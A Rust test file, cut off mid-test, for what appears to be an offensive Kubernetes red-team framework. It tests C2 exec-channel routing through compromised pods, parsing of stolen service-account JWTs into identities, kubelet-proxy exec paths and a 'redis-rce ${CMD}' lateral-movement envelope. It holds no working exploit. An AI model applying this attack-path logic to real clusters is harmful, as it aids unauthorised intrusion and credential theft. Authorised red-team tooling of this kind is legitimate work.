use std::collections::HashMap;

use armory::{Armory, Procedure, ProcedureOperation, Ttp, TtpParam};
use c2::{ExecTtp, ExecutionOperation, TtpExecuted, BUILTIN_C2_ID};
use ran_domain::{
    AccessLevel, AuthenticatesTo, BinaryPresence, C2Server, Container, ContainerEscape, Contains,
    Entity, EntityId, JwToken, K8sCluster, K8sCredential, K8sNode, KubeletExecSink,
    KubeletExecSource, Namespace, OperatorHost, OutputTransformKind, Pod, PodExec, RbacPermission,
    RceCanExec, RunsOn, ServiceAccount, ServiceAccountToken, SessionInfo, SessionStatus, Uses,
};

use super::{Campaign, ExecChannel, ExecuteActionError, ExecuteActionRequest};

#[path = "client_execution_tests.rs"]
mod client_execution_tests;

/// Insert a relation directly into the campaign's knowledge graph.
fn push_relation(campaign: &mut Campaign, rel: &dyn ran_domain::Relation) {
    campaign.insert_relation(rel);
}

// ---------------------------------------------------------------------------
// Entity-id aliases (ids that changed under their holders after a merge)
// ---------------------------------------------------------------------------

/// An `UnknownSystem` folded into the pod discovered at the same IP: the same
/// id change the promotion path makes, taken through `IpBasedSystemMergeAnalyzer`.
#[test]
fn a_merged_away_system_id_resolves_to_the_surviving_pod() {
    use ran_domain::UnknownSystem;

    let mut campaign = Campaign::bootstrap("ran", K8sCluster::new("test-cluster"));
    let mut system = UnknownSystem::new("10.244.0.9");
    system.system.sessions.push(SessionInfo {
        id: "s1".to_string(),
        kind: "tcp".to_string(),
        port: Some(4444),
        status: SessionStatus::Active,
    });
    let stale_id = system.entity_id();
    campaign.insert_entity(&system);

    let pod = Pod::new("netshoot", "default");
    let pod_id = pod.entity_id();
    let mut facts = crate::FactsUpdate::default();
    facts.new_entities.push(Box::new(pod));
    facts
        .entity_aliases
        .insert((stale_id.clone(), pod_id.clone()));
    campaign.apply_facts(&facts);

    assert_eq!(campaign.canonical_entity_id(&stale_id.0), pod_id.0);
    assert_eq!(
        campaign
            .get_system_entity(&stale_id.0)
            .map(|e| e.entity().entity_id()),
        Some(pod_id.clone()),
        "a lookup by the merged-away id must reach the pod"
    );
    let channel = campaign
        .resolve_exec_channel(&stale_id.0)
        .expect("the session that came with the system must still be reachable");
    assert_eq!(channel.backend_id, "session/s1");
}

#[test]
fn entity_display_name_follows_merged_identity_until_removal() {
    let mut campaign = Campaign::bootstrap("ran", K8sCluster::new("demo"));
    let system = ran_domain::UnknownSystem::new("db");
    let stale = system.entity_id();
    campaign.insert_entity(&system);
    campaign
        .set_entity_display_name(&stale.0, "Primary")
        .unwrap();

    let pod = Pod::new("db", "default");
    let id = pod.entity_id();
    let mut facts = crate::FactsUpdate::default();
    facts.new_entities.push(Box::new(pod.clone()));
    facts.entity_aliases.insert((stale.clone(), id.clone()));
    campaign.apply_facts(&facts);
    assert_eq!(campaign.entity_display_name(&id), Some("Primary"));
    assert_eq!(campaign.entity_display_name(&stale), None);
    assert_eq!(
        campaign.set_entity_display_name(&stale.0, " Replica "),
        Ok((id.0.clone(), "Replica".to_owned()))
    );
    campaign.insert_entity(&pod);
    assert_eq!(campaign.entity_display_name(&id), Some("Replica"));

    campaign.remove_entity_by_id(&id);
    assert_eq!(
        campaign.set_entity_display_name(&id.0, "Missing"),
        Err(super::DisplayNameError::UnknownEntity)
    );
    campaign.insert_entity(&pod);
    assert_eq!(campaign.entity_display_name(&id), None);
    campaign.set_entity_display_name(&id.0, "New").unwrap();
    campaign.reset("ran", K8sCluster::new("demo"));
    assert_eq!(campaign.entity_display_name(&id), None);
}

#[test]
fn network_rediscovery_does_not_pull_an_authoritative_pod_out_of_its_namespace() {
    use ran_domain::NameConfidence;

    let mut campaign = Campaign::bootstrap("ran", K8sCluster::new("test-cluster"));
    let cluster_id = EntityId::new("k8s/cluster/test-cluster");
    let namespace = Namespace::new("demo");
    let namespace_id = namespace.entity_id();
    campaign.insert_entity(&namespace);
    push_relation(
        &mut campaign,
        &Contains::new(cluster_id.0.clone(), namespace_id.0.clone()),
    );

    let mut authoritative_pod = Pod::new("console", "demo");
    authoritative_pod.meta.name_confidence = NameConfidence::Authoritative;
    authoritative_pod
        .system
        .ips
        .push("10.244.0.9".parse().unwrap());
    let authoritative_id = authoritative_pod.entity_id();
    campaign.insert_entity(&authoritative_pod);
    push_relation(
        &mut campaign,
        &Contains::new(namespace_id.0.clone(), authoritative_id.0.clone()),
    );

    let mut scan_placeholder = Pod::new("pod-10-244-0-9", "");
    scan_placeholder.meta.namespace = None;
    scan_placeholder
        .system
        .ips
        .push("10.244.0.9".parse().unwrap());
    let placeholder_id = scan_placeholder.entity_id();
    let mut update = crate::FactsUpdate::default();
    update.new_entities.push(Box::new(scan_placeholder));

    let rules = crate::analyzers::default_rules();
    let facts = crate::rules::run_rules_fixpoint(&campaign, &rules, update);
    assert!(facts
        .entity_aliases
        .contains(&(placeholder_id, authoritative_id.clone())));
    campaign.apply_facts(&facts);

    assert!(campaign
        .graph
        .targets_of(&namespace_id, "contains")
        .contains(&&authoritative_id));
    assert!(!campaign
        .graph
        .targets_of(&cluster_id, "contains")
        .contains(&&authoritative_id));
}

/// Aliases only ever cover ids that nothing answers to. An id that names a live
/// entity is that entity, whatever the table says - otherwise a later, genuine
/// `node/netshoot` would be shadowed by a reverse shell's old guess.
#[test]
fn an_alias_never_shadows_a_live_entity() {
    let mut campaign = Campaign::bootstrap("ran", K8sCluster::new("test-cluster"));
    let node = K8sNode::new("netshoot");
    let node_id = node.entity_id();
    let pod_id = EntityId::new("ns/?/pod/netshoot");

    campaign.record_entity_alias(&node_id, &pod_id);
    assert_eq!(
        campaign.canonical_entity_id(&node_id.0),
        pod_id.0,
        "while nothing answers to the id, the alias applies"
    );

    campaign.insert_entity(&node);
    assert_eq!(
        campaign.canonical_entity_id(&node_id.0),
        node_id.0,
        "once the id names a real entity, the alias must not redirect it"
    );
}

/// Chained merges: a foothold's id is rewritten twice (C2 guess → system →
/// pod), and the C2 still only knows the id it started with.
#[test]
fn a_chain_of_aliases_resolves_to_the_last_surviving_id() {
    let mut campaign = Campaign::bootstrap("ran", K8sCluster::new("test-cluster"));
    let pod = Pod::new("netshoot", "?");
    let pod_id = pod.entity_id();
    campaign.insert_entity(&pod);

    campaign.record_entity_alias(
        &EntityId::new("node/netshoot"),
        &EntityId::new("system/netshoot"),
    );
    campaign.record_entity_alias(&EntityId::new("system/netshoot"), &pod_id);

    assert_eq!(campaign.canonical_entity_id("node/netshoot"), pod_id.0);
}

/// A cyclic table is malformed, but it must not hang the resolver.
#[test]
fn a_cyclic_alias_pair_terminates() {
    let mut campaign = Campaign::bootstrap("ran", K8sCluster::new("test-cluster"));
    let a = EntityId::new("system/a");
    let b = EntityId::new("system/b");
    campaign.record_entity_alias(&a, &b);
    campaign.record_entity_alias(&b, &a);

    let resolved = campaign.canonical_entity_id(&a.0);
    assert!(resolved == a.0 || resolved == b.0);
}
use crate::failure_analyzers::FAILURE_ANALYZER_EFFECT_ID;
use crate::ParseResult;

fn sample_exec_ttp(target_id: &str, effects: Vec<&str>) -> ExecTtp {
    ExecTtp {
        participant: None,
        id: "cmd-1".to_string(),
        ttp: Ttp {
            description: "test".to_string(),
            effects: effects.into_iter().map(str::to_string).collect(),
            procedures: vec![Procedure::new("shell", "env")],
            ..Ttp::new("ttp-test", "Test TTP", "Discovery")
        },
        procedure: Procedure::new("shell", "env"),
        operation: c2::ExecutionOperation::Shell {
            command: "env".to_string(),
        },
        args: HashMap::new(),
        target_id: target_id.to_string(),
        exec_chain: vec![target_id.to_string()],
        exec_system_id: String::new(),
        execution_environment: Some(ran_domain::ExecutionEnvironment {
            system_id: Some(target_id.into()),
            tool: Some("env".into()),
            auth_identity_id: None,
        }),
        transport_environment: None,
        auth_identity_id: None,
        started_at_ms: 0,
        execution_timeout_seconds: c2::DEFAULT_EXECUTION_TIMEOUT_SECONDS,
        output_transform: None,
        is_cleanup: false,
        reasoning: String::new(),
    }
}

fn sample_event(stdout: &str) -> TtpExecuted {
    TtpExecuted {
        id: "evt-1".to_string(),
        success: true,
        results: vec![stdout.to_string(), String::new()],
        exit_code: 0,
        fail_reason: String::new(),
        session_connected: None,
    }
}

fn sample_failed_event(fail_reason: &str) -> TtpExecuted {
    TtpExecuted {
        id: "evt-1".to_string(),
        success: false,
        results: vec![fail_reason.to_string()],
        exit_code: 1,
        fail_reason: fail_reason.to_string(),
        session_connected: None,
    }
}

#[test]
fn partial_execution_is_successful_and_persisted_as_partial() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let cmd = sample_exec_ttp(BUILTIN_C2_ID, vec![]);
    let event = sample_event("redirector is usable but externally managed");

    let processing = campaign
        .on_ttp_executed_with_outcome(&cmd, &event, true)
        .expect("partial execution should be recorded");

    assert!(processing.effective_success);
    assert!(processing.effective_partial);
    let record = campaign
        .get_execution_records()
        .last()
        .expect("the execution record is retained");
    assert!(record.success);
    assert!(record.partial);
}

#[test]
fn successful_file_content_with_failure_like_prose_stays_successful() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("redis", "default");
    let target_id = pod.entity_id().0;
    campaign.entities.insert_typed(pod);

    let cmd = sample_exec_ttp(&target_id, vec!["file:content(/etc/redis/redis.conf)"]);
    let event = sample_event(
        "# Clients cannot change this setting.\n\
         # Examples of possible errors include forbidden, permission denied,\n\
         # access denied, connection refused, and timed out.",
    );

    let processing = campaign
        .on_ttp_executed(&cmd, &event)
        .expect("successful file content should be processed");

    assert!(processing.effective_success);
    assert!(processing.effective_fail_reason.is_empty());
    assert!(processing
        .parse_audits
        .iter()
        .all(|audit| audit.effect_id != FAILURE_ANALYZER_EFFECT_ID));

    let record = campaign
        .get_execution_records()
        .last()
        .expect("the execution record is retained");
    assert!(record.success);
    assert!(record.fail_reason.is_empty());

    let system = campaign
        .get_system_entity(&target_id)
        .expect("the target system is retained");
    assert!(system
        .entity()
        .system()
        .files
        .contains(&"/etc/redis/redis.conf".to_string()));
}

#[test]
fn successful_delete_pod_effect_removes_target_from_campaign_graph() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("victim", "default");
    let pod_id = pod.entity_id();
    campaign.insert_entity(&pod);
    push_exec_edge(&mut campaign, BUILTIN_C2_ID, &pod_id.0);

    let cmd = sample_exec_ttp(&pod_id.0, vec!["delete k8s.Pod"]);
    let processing = campaign
        .on_ttp_executed(&cmd, &sample_event("pod deleted"))
        .expect("delete effect should be processed");

    assert!(processing.effective_success);
    assert!(processing.updates.removed_entities.contains(&pod_id));
    assert!(campaign.get_system_entity(&pod_id.0).is_none());
    assert!(!campaign.graph.contains(&pod_id));
}

#[test]
fn failed_delete_pod_effect_keeps_target_in_campaign_graph() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("victim", "default");
    let pod_id = pod.entity_id();
    campaign.insert_entity(&pod);

    let cmd = sample_exec_ttp(&pod_id.0, vec!["delete k8s.Pod"]);
    let processing = campaign
        .on_ttp_executed(&cmd, &sample_failed_event("forbidden"))
        .expect("failed action should still be recorded");

    assert!(!processing.effective_success);
    assert!(campaign.get_system_entity(&pod_id.0).is_some());
    assert!(campaign.graph.contains(&pod_id));
}

#[test]
fn bootstrap_without_local_credential_contains_c2_and_cluster_entities() {
    let campaign = Campaign::bootstrap(
        "Ran",
        K8sCluster::new("dev-cluster")
            .with_context_name(Some("dev-context".to_string()))
            .with_server(Some("https://127.0.0.1:6443".to_string())),
    );

    // The operator host always exists now - it is the target of the Read Local
    // Kubeconfig TTP that establishes Ran's identity - so even without a local
    // credential we have OperatorHost + C2 + cluster.
    assert_eq!(campaign.entity_count(), 3);
    let operator_host_id = EntityId::new("system/operator-host");
    assert!(campaign
        .entities
        .contains::<OperatorHost>(&operator_host_id));
    assert!(campaign
        .entities
        .contains::<C2Server>(&EntityId::new(BUILTIN_C2_ID)));
    assert!(campaign
        .entities
        .contains::<K8sCluster>(&EntityId::new("k8s/cluster/dev-cluster")));
    assert!(campaign
        .graph
        .targets_of(&operator_host_id, "contains")
        .contains(&&EntityId::new(BUILTIN_C2_ID)));
}

#[test]
fn history_queries_preserve_record_and_audit_order() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("test"));
    let cmd = sample_exec_ttp("target", vec![]);
    for (id, output) in [("b", "first"), ("a", "empty")] {
        let mut record = crate::ExecutionRecord::from_execution(&cmd, &sample_event(output));
        record.id = id.into();
        campaign.append_execution_record(record);
    }
    for (id, effect) in [
        ("b", "second-effect"),
        ("orphan", "unused"),
        ("b", "first-effect"),
    ] {
        campaign.parse_audits.push(crate::ParseAudit {
            cmd_id: id.into(),
            effect_id: effect.into(),
            ttp_id: cmd.ttp.id.clone(),
            target_id: cmd.target_id.clone(),
            parser_version: String::new(),
            raw_output_hash: String::new(),
            raw_output_preview: String::new(),
            parse_result: ParseResult::Parsed,
            detail: String::new(),
            inferred_facts_written: 0,
        });
    }

    let entries = campaign.audited_execution_records();
    let [(first, first_audits), (second, second_audits)] = entries.as_slice() else {
        panic!("expected two history records");
    };
    assert_eq!(first.results[0], "first");
    assert_eq!(second.results[0], "empty");
    assert!(second_audits.is_empty());
    let (record, audits) = campaign.audited_execution_record("b").unwrap();
    assert_eq!(record.results[0], "first");
    for audits in [first_audits, &audits] {
        assert_eq!(
            audits
                .iter()
                .map(|a| a.effect_id.as_str())
                .collect::<Vec<_>>(),
            ["second-effect", "first-effect"]
        );
    }
    assert!(campaign.audited_execution_record("orphan").is_none());
}

#[test]
fn on_ttp_executed_records_no_parser_audit_for_unknown_effect() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let pod = Pod::new("demo", "default");
    let target_id = pod.entity_id().0;
    campaign.entities.insert_typed(pod);

    let cmd = sample_exec_ttp(&target_id, vec!["sys.unknown"]);
    let event = sample_event("X=1\n");

    let processed = campaign.on_ttp_executed(&cmd, &event).unwrap();

    assert_eq!(processed.parse_audits.len(), 1);
    assert!(matches!(
        processed.parse_audits[0].parse_result,
        ParseResult::NoParser
    ));
}

#[test]
fn on_ttp_executed_parses_sys_envvar_into_target_system_info() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let pod = Pod::new("demo", "default");
    let target_id = pod.entity_id().0;
    campaign.entities.insert_typed(pod);

    let cmd = sample_exec_ttp(&target_id, vec!["sys.envvar"]);
    let event = sample_event("HOME=/root\nPATH=/usr/bin\n");

    let processed = campaign.on_ttp_executed(&cmd, &event).unwrap();

    assert_eq!(processed.parse_audits.len(), 1);
    assert!(matches!(
        processed.parse_audits[0].parse_result,
        ParseResult::Parsed
    ));

    let target = campaign.get_system_entity(&target_id).unwrap();
    let env_vars = &target.entity().system().env_vars;
    assert_eq!(env_vars.get("HOME"), Some(&"/root".to_string()));
    assert_eq!(env_vars.get("PATH"), Some(&"/usr/bin".to_string()));
}

#[test]
fn on_ttp_executed_connects_stored_sa_token_claims_to_the_graph() {
    use base64::engine::general_purpose::URL_SAFE_NO_PAD;
    use base64::Engine;

    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let redis = Pod::new("oopservability-redis-67dd89d6f6-qj2ct", "?");
    let redis_id = redis.entity_id().0;
    campaign.entities.insert_typed(redis);

    let payload = r#"{
        "kubernetes.io": {
            "namespace": "agent-system",
            "pod": {"name": "agent-orchestrator-5c968b87cc-zrlfb", "uid": "pod-uid"},
            "serviceaccount": {"name": "agent-orchestrator", "uid": "sa-uid"}
        },
        "sub": "system:serviceaccount:agent-system:agent-orchestrator"
    }"#;
    let token = format!(
        "{}.{}.signature",
        URL_SAFE_NO_PAD.encode(r#"{"alg":"RS256","typ":"JWT"}"#),
        URL_SAFE_NO_PAD.encode(payload)
    );
    let mut cmd = sample_exec_ttp(&redis_id, vec!["rawServiceaccountToken"]);
    cmd.procedure.run_on_target = Some(false);
    cmd.args.insert("TARGET_ID".to_string(), redis_id.clone());
    let event = sample_event(&token);

    let processed = campaign.on_ttp_executed(&cmd, &event).unwrap();

    assert!(matches!(
        processed.parse_audits[0].parse_result,
        ParseResult::Parsed
    ));
    assert!(campaign
        .entities
        .contains::<ServiceAccount>(&EntityId::new("ns/agent-system/sa/agent-orchestrator")));
    assert!(campaign.entities.contains::<Pod>(&EntityId::new(
        "ns/agent-system/pod/agent-orchestrator-5c968b87cc-zrlfb"
    )));
    assert!(
        campaign.entities.contains::<Pod>(&EntityId::new(&redis_id)),
        "the storage target must not be aliased into the token's workload"
    );
}

#[test]
fn on_ttp_executed_moves_an_empty_namespace_pod_session_to_the_jwt_identity() {
    use base64::engine::general_purpose::URL_SAFE_NO_PAD;
    use base64::Engine;

    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let mut stale_pod = Pod::new("fee", "");
    stale_pod.system.sessions.push(SessionInfo {
        id: "c2-ran-1337".to_string(),
        kind: "tcp".to_string(),
        port: Some(1337),
        status: SessionStatus::Active,
    });
    let stale_id = stale_pod.entity_id();
    campaign.entities.insert_typed(stale_pod);

    let payload = r#"{
        "kubernetes.io": {
            "namespace": "default",
            "pod": {"name": "fee", "uid": "pod-uid"},
            "serviceaccount": {"name": "default", "uid": "sa-uid"}
        },
        "sub": "system:serviceaccount:default:default"
    }"#;
    let token = format!(
        "{}.{}.signature",
        URL_SAFE_NO_PAD.encode(r#"{"alg":"RS256","typ":"JWT"}"#),
        URL_SAFE_NO_PAD.encode(payload)
    );
    let mut cmd = sample_exec_ttp(&stale_id.0, vec!["rawServiceaccountToken"]);
    cmd.args.insert("TARGET_ID".to_string(), stale_id.0.clone());

    let processed = campaign
        .on_ttp_executed(&cmd, &sample_event(&token))
        .unwrap();

    assert!(matches!(
        processed.parse_audits[0].parse_result,
        ParseResult::Parsed
    ));
    let preferred_id = EntityId::new("ns/default/pod/fee");
    assert!(!campaign.entities.contains::<Pod>(&stale_id));
    assert!(campaign.entities.contains::<Pod>(&preferred_id));
    assert_eq!(campaign.canonical_entity_id(&stale_id.0), preferred_id.0);
    let channel = campaign
        .resolve_exec_channel(&stale_id.0)
        .expect("the merged pod should retain its active session");
    assert_eq!(channel.backend_id, "session/c2-ran-1337");
}

#[test]
fn on_ttp_executed_derives_cluster_facts_from_injected_env_vars() {
    // End-to-end: `sys.envvar` writes the variables straight onto the committed
    // entity via `apply_system_update`, so `KubeEnvVarAnalyzer` has to pick them
    // up from a scan of campaign state rather than from `new_entities`.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let pod = Pod::new("demo", "shop");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let cmd = sample_exec_ttp(&target_id, vec!["sys.envvar"]);
    let event = sample_event(
        "HOME=/root\n\
         KUBERNETES_SERVICE_HOST=10.96.0.1\n\
         KUBERNETES_SERVICE_PORT=443\n\
         KUBERNETES_SERVICE_PORT_HTTPS=443\n\
         REDIS_SERVICE_HOST=10.0.0.10\n\
         REDIS_SERVICE_PORT=6379\n",
    );

    campaign.on_ttp_executed(&cmd, &event).unwrap();

    // The master service always lands in `default`, the linked one in the pod's
    // own namespace.
    let services: Vec<String> = campaign
        .entities
        .values::<ran_domain::K8sService>()
        .map(|s| s.entity_id().0)
        .collect();
    assert!(
        services.contains(&"ns/default/svc/kubernetes".to_string()),
        "expected the kubernetes service, got: {:?}",
        services
    );
    assert!(
        services.contains(&"ns/shop/svc/redis".to_string()),
        "expected redis in the pod's namespace, got: {:?}",
        services
    );

    let relations = campaign.get_relations();
    assert!(
        relations.iter().any(|r| r.name == "can-reach"
            && r.source_id == target_id
            && r.target_id == "ns/default/svc/kubernetes"),
        "expected can-reach(pod → kubernetes service)"
    );

    // The cluster address is now known from inside the cluster.
    let cluster = campaign
        .entities
        .values::<K8sCluster>()
        .next()
        .expect("cluster");
    assert_eq!(cluster.server.as_deref(), Some("https://10.96.0.1:443"));
}

#[test]
fn on_ttp_executed_marks_exec_pod_running_before_kubelet_source_inference() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));

    let pod = Pod::new("attacker", "default");
    let pod_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);

    let node = K8sNode::new("worker-1");
    let node_id = node.entity_id().0.clone();
    campaign.entities.insert_typed(node);

    let mut sa = ServiceAccount::new("attacker-sa", "default");
    sa.entitlements
        .push(RbacPermission::new("get", "nodes/proxy"));
    let sa_id = sa.entity_id();
    campaign.entities.insert_typed(sa);
    campaign.insert_relation(&Uses::new(pod_id.clone(), sa_id.0));

    let mut cmd = sample_exec_ttp(&pod_id, vec!["k8s.kubelet-exec-source(sys, all(k8s.node))"]);
    cmd.procedure.command = "ran-ws -- ${CMD}".to_string();

    let event = sample_event("ok\n");
    let _processed = campaign.on_ttp_executed(&cmd, &event).unwrap();

    let pod_after = campaign
        .entities
        .find::<Pod>(&EntityId::new(&pod_id))
        .expect("pod should exist after execution");
    assert!(
        pod_after.is_running,
        "successful execution should mark pod as running"
    );

    let has_kubelet_source = campaign
        .graph
        .targets_of(&EntityId::new(&pod_id), "kubelet-exec")
        .iter()
        .any(|id| id.0 == node_id);
    assert!(
        has_kubelet_source,
        "expected kubelet-exec source relation from pod to node"
    );

    let record = campaign
        .get_execution_records()
        .last()
        .expect("execution record");
    assert!(record.discovered_relations.iter().any(|relation| {
        relation.name == "kubelet-exec"
            && relation.source_id == pod_id
            && relation.target_id == node_id
            && relation.is_exec_channel
    }));
    assert!(record
        .discovered_relations
        .iter()
        .all(|relation| !relation.target_id.eq_ignore_ascii_case("all(k8s.node)")));
}

#[test]
fn on_ttp_executed_failure_records_known_failure_audit() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let cmd = sample_exec_ttp("ns/default/pod", vec!["sys.envvar"]);
    let event = sample_failed_event(
        "invalid pod target id 'ns/default/pod': expected format ns/<namespace>/pod/<pod-name>",
    );

    let processed = campaign.on_ttp_executed(&cmd, &event).unwrap();

    assert_eq!(processed.parse_audits.len(), 1);
    assert!(matches!(
        processed.parse_audits[0].parse_result,
        ParseResult::KnownFailure
    ));
    assert_eq!(
        processed.parse_audits[0].effect_id,
        FAILURE_ANALYZER_EFFECT_ID
    );
}

#[test]
fn on_ttp_executed_failure_records_unknown_format_when_unclassified() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev-cluster"));
    let cmd = sample_exec_ttp("ns/default/pod/demo", vec!["sys.envvar"]);
    let event = sample_failed_event("something odd happened");

    let processed = campaign.on_ttp_executed(&cmd, &event).unwrap();

    assert_eq!(processed.parse_audits.len(), 1);
    assert!(matches!(
        processed.parse_audits[0].parse_result,
        ParseResult::UnknownFormat
    ));
    assert_eq!(
        processed.parse_audits[0].effect_id,
        FAILURE_ANALYZER_EFFECT_ID
    );
}

// ---------------------------------------------------------------------------
// resolve_exec_channel tests
// ---------------------------------------------------------------------------

fn push_exec_edge(campaign: &mut Campaign, source_id: &str, target_id: &str) {
    push_relation(campaign, &PodExec::new(source_id, target_id));
}

fn push_kubelet_exec_edge(campaign: &mut Campaign, source_id: &str, target_id: &str) {
    push_relation(campaign, &KubeletExecSink::new(source_id, target_id));
}

#[test]
fn resolve_exec_channel_returns_builtin_for_can_exec_relation() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("target", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "sa/default/some-sa", &target_id);

    let ch = campaign
        .resolve_exec_channel(&target_id)
        .expect("should find channel");
    assert_eq!(ch, ExecChannel::direct(BUILTIN_C2_ID));
}

#[test]
fn resolve_exec_channel_uses_c2_source_backend_from_direct_edge() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("target", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_exec_edge(&mut campaign, "c2/sliver", &target_id);

    let ch = campaign
        .resolve_exec_channel(&target_id)
        .expect("should find direct c2 backend channel");
    assert_eq!(ch.backend_id, "c2/sliver");
    assert!(ch.hops.is_empty());
}

#[test]
fn resolve_exec_channel_rejects_orphan_kubelet_sink_as_a_direct_entry() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));
    let pod = Pod::new("target", "default");
    let target_id = pod.entity_id().0.clone();
    campaign.entities.insert_typed(pod);
    push_kubelet_exec_edge(&mut campaign, "node/node-a", &target_id);

    assert!(
        campaign.resolve_exec_channel(&target_id).is_err(),
        "a kubelet sink does not establish a native C2 entry"
    );
}

#[test]
fn resolve_exec_channel_returns_via_compromised_intermediate() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    // Compromised pod (has exec foothold - C2 can reach it via k8s.can-exec)
    let mut attacker = Pod::new("attacker", "default");
    attacker.system.access_level = AccessLevel::Exec;
    let attacker_id = attacker.entity_id().0.clone();
    campaign.entities.insert_typed(attacker);
    push_exec_edge(&mut campaign, "sa/default/ran", &attacker_id);

    // Target pod (no direct exec edge from C2)
    let target = Pod::new("target", "default");
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);

    // Attacker → target via k8s.can-exec
    push_exec_edge(&mut campaign, &attacker_id, &target_id);

    let ch = campaign
        .resolve_exec_channel(&target_id)
        .expect("should find channel");
    assert_eq!(ch.backend_id, BUILTIN_C2_ID);
    assert_eq!(ch.hops, vec![attacker_id]);
    assert_eq!(ch.edges.len(), 1);
}

#[test]
fn resolve_exec_channel_finds_path_via_kubelet_source_and_sink() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    let mut attacker = Pod::new("entry-hall-pod", "default");
    attacker.system.access_level = AccessLevel::Exec;
    attacker.system.set_binary("ranplant", "/tmp/ranplant");
    let attacker_id = attacker.entity_id().0.clone();
    campaign.entities.insert_typed(attacker);
    push_exec_edge(&mut campaign, "sa/default/ran", &attacker_id);

    let node = K8sNode::new("cplane-01");
    let node_id = node.entity_id().0.clone();
    campaign.entities.insert_typed(node);

    let target = Pod::new("argocd-application-controller-0", "argocd");
    let target_id = target.entity_id().0.clone();
    campaign.entities.insert_typed(target);

    push_relation(
        &mut campaign,
        &ran_domain::KubeletExecSource::new(&attacker_id, &node_id),
    );
    push_kubelet_exec_edge(&mut campaign, &node_id, &target_id);

    let ch = campaign
        .resolve_exec_channel(&target_id)
        .expect("should resolve through kubelet source + sink chain");

    assert_eq!(ch.backend_id, BUILTIN_C2_ID);
    assert_eq!(ch.hops, vec![attacker_id.clone(), node_id.clone()]);
    assert!(ch.exec_target_id.is_none());
    assert_eq!(ch.kubelet_plans.len(), 1);
}

#[test]
fn resolve_exec_channel_multi_hop_bfs() {
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    // p1: compromised pod C2 can exec into (via k8s.can-exec from a non-pod)
    let mut p1 = Pod::new("p1", "default");
    p1.system.access_level = AccessLevel::Exec;
    let p1_id = p1.entity_id().0.clone();
    campaign.entities.insert_typed(p1);
    push_exec_edge(&mut campaign, "sa/default/ran", &p1_id);

    // p2: intermediate pod reachable from p1
    let p2 = Pod::new("p2", "default");
    let p2_id = p2.entity_id().0.clone();
    campaign.entities.insert_typed(p2);

    // p3 (target): reachable from p2
    let p3 = Pod::new("p3", "default");
    let p3_id = p3.entity_id().0.clone();
    campaign.entities.insert_typed(p3);

    push_exec_edge(&mut campaign, &p1_id, &p2_id);
    push_exec_edge(&mut campaign, &p2_id, &p3_id);

    let ch = campaign
        .resolve_exec_channel(&p3_id)
        .expect("should find 2-hop path");
    assert_eq!(ch.backend_id, BUILTIN_C2_ID);
    assert_eq!(
        ch.hops,
        vec![p1_id.clone(), p2_id.clone()],
        "hops must be [p1, p2]"
    );
    assert!(ch.exec_target_id.is_none());
}

#[test]
fn resolve_exec_channel_follows_rce_can_exec_edge() {
    // Regression: after lateral movement creates rce.can-exec(entry-hall, redis),
    // subsequent commands targeting redis must succeed via the hop through entry-hall.
    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    // C2 has direct kubectl exec into entry-hall (via k8s.can-exec from a non-pod)
    let entry_hall = Pod::new("entry-hall-xyz", "default");
    let entry_hall_id = entry_hall.entity_id().0.clone();
    campaign.entities.insert_typed(entry_hall);
    push_exec_edge(&mut campaign, "sa/default/ran", &entry_hall_id);

    // Lateral movement established rce.can-exec from entry-hall to redis
    let redis = Pod::new("redis.10-244-1-3", "oopservability");
    let redis_id = redis.entity_id().0.clone();
    campaign.entities.insert_typed(redis);
    push_relation(
        &mut campaign,
        &RceCanExec::new(&entry_hall_id, &redis_id).with_envelope("redis-rce ${CMD}"),
    );

    let ch = campaign
        .resolve_exec_channel(&redis_id)
        .expect("should find channel via rce.can-exec edge");
    assert_eq!(ch.backend_id, BUILTIN_C2_ID);
    assert_eq!(
        ch.hops,
        vec![entry_hall_id],
        "should hop through entry-hall"
    );
    assert!(ch.exec_target_id.is_none());
}

#[test]
fn resolve_exec_channel_prefers_last_foothold_chain_for_follow_up() {
    use crate::execution_record::ExecutionRecord;

    let mut campaign = Campaign::bootstrap("Ran", K8sCluster::new("dev"));

    // entry-hall is a direct foothold.
    let entry = Pod::new("entry-hall", "dungeon");
    let entry_id = entry.entity_id().0.clone();
    campaign.entities.insert_typed(entry);
    push_exec_edge(&mut campaign, "sa/default/ran", &entry_id);

    // redis is target.
    let redis = Pod::new("redis.10-244-1-7", "oopservability");
    let redis_id = redis.entity_id().0.clone();
    campaign.entities.insert_typed(redis);

    // Lateral chain from entry-hall to redis exists.
    push_relation(
        &mut campaign,
        &RceCanExec::new(&entry_id, &redis_id).with_envelope("redis-rce ${CMD}"),
    );

